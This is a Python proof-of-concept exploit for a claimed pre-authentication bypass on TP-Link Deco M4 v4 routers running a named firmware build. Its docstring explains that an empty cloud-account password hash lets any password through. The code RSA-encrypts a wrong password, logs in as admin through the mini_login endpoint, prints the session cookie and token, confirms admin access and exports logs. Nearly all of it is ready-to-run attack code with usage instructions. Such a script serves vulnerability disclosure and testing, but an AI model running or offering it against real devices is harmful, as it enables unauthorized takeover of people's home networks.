#!/usr/bin/env python3
"""
DECOM4-F1 - TP-Link Deco M4 v4 pre-authentication authentication bypass
Tested on: Deco M4 v4, firmware 4.0_en_1.1.2 Build 20231227 Rel.84005

The web login verifies the password only against accountmgnt.cloud_account.shadow.
When that option is absent (factory-fresh unit, locally configured unit without a
TP-Link cloud account, or unit whose cloud account state was cleared), the shadow
is an empty string and crypt(password, "") == "" is always true, so any password
is accepted and a valid admin session is issued.

Usage: python3 poc.py <host> [port]
Example: python3 poc.py 192.168.0.1
Then the script prints the sysauth cookie and stok and verifies admin access.
"""
import json
import os
import sys
import urllib.error
import urllib.parse
import urllib.request

def rsa_encrypt_pkcs1v15(message: bytes, n: int, e: int) -> str:
    k = (n.bit_length() + 7) // 8
    ps = bytearray()
    while len(ps) < k - len(message) - 3:
        b = os.urandom(1)[0]
        if b:
            ps.append(b)
    block = b"\x00\x02" + bytes(ps) + b"\x00" + message
    m = int.from_bytes(block, "big")
    return pow(m, e, n).to_bytes(k, "big").hex().upper()

def http(url, body=None, cookie=None, timeout=10):
    headers = {}
    data = None
    if body is not None:
        data = json.dumps(body).encode()
        headers["Content-Type"] = "application/json"
    if cookie:
        headers["Cookie"] = cookie
    req = urllib.request.Request(url, data=data, headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.status, resp.headers, resp.read()
    except urllib.error.HTTPError as ex:
        return ex.code, ex.headers, ex.read()

def main():
    if len(sys.argv) < 2:
        print(__doc__)
        return 2
    host = sys.argv[1]
    port = sys.argv[2] if len(sys.argv) > 2 else "80"
    if "://" in host:
        base = host.rstrip("/") + "/cgi-bin/luci"
    else:
        base = "http://%s:%s/cgi-bin/luci" % (host, port)

    # Step 1: public RSA key (unauthenticated, form=keys is not payload-encrypted)
    st, _, body = http(base + "/login?form=keys&operation=read")
    info = json.loads(body)
    n = int(info["result"]["password"][0], 16)
    e = int(info["result"]["password"][1], 16)
    print("[1] public key bits: %d" % n.bit_length())

    # Step 2: encrypt a password that is deliberately wrong
    wrong = b"decom4-f1-wrong-password"
    cipher = rsa_encrypt_pkcs1v15(wrong, n, e)
    print("[2] wrong password: %r" % wrong)

    # Step 3: mini_login is exempt from payload encryption
    st, headers, body = http(
        base + "/login?form=mini_login&operation=login",
        {"form": "mini_login", "operation": "login",
         "params": {"username": "admin", "password": cipher}})
    print("[3] login status: %s" % st)
    print("    response: %s" % body.decode("utf-8", "replace")[:200])
    setcookie = headers.get("Set-Cookie")
    if not setcookie:
        print("[-] no session cookie returned; target is not in the vulnerable state")
        return 1
    cookie = setcookie.split(";")[0]
    try:
        stok = json.loads(body)["result"]["stok"]
    except Exception:
        print("[-] no stok in response")
        return 1
    print("[+] authenticated as admin: %s  stok=%s" % (cookie, stok))

    # Step 4: prove administrative access (form=envar is also not payload-encrypted)
    st, _, body = http(base + "/;stok=" + stok + "/admin/system?form=envar&operation=read",
                       cookie=cookie)
    print("[4] GET /admin/system?form=envar&operation=read -> %s %s" % (st, body.decode("utf-8", "replace")[:200]))
    if b'"success":true' in body or b'"error_code":0' in body:
        print("[+] admin access confirmed")
        # Step 5 (optional): administrator-only log export, exempt from payload encryption
        st, hdrs, body = http(base + "/;stok=" + stok +
                              "/admin/log_export?form=save_log&operation=save", cookie=cookie)
        print("[5] GET /admin/log_export?form=save_log&operation=save -> %s %s"
              % (st, hdrs.get("Content-Disposition")))
        return 0
    print("[?] unexpected response")
    return 1

if __name__ == "__main__":
    sys.exit(main())
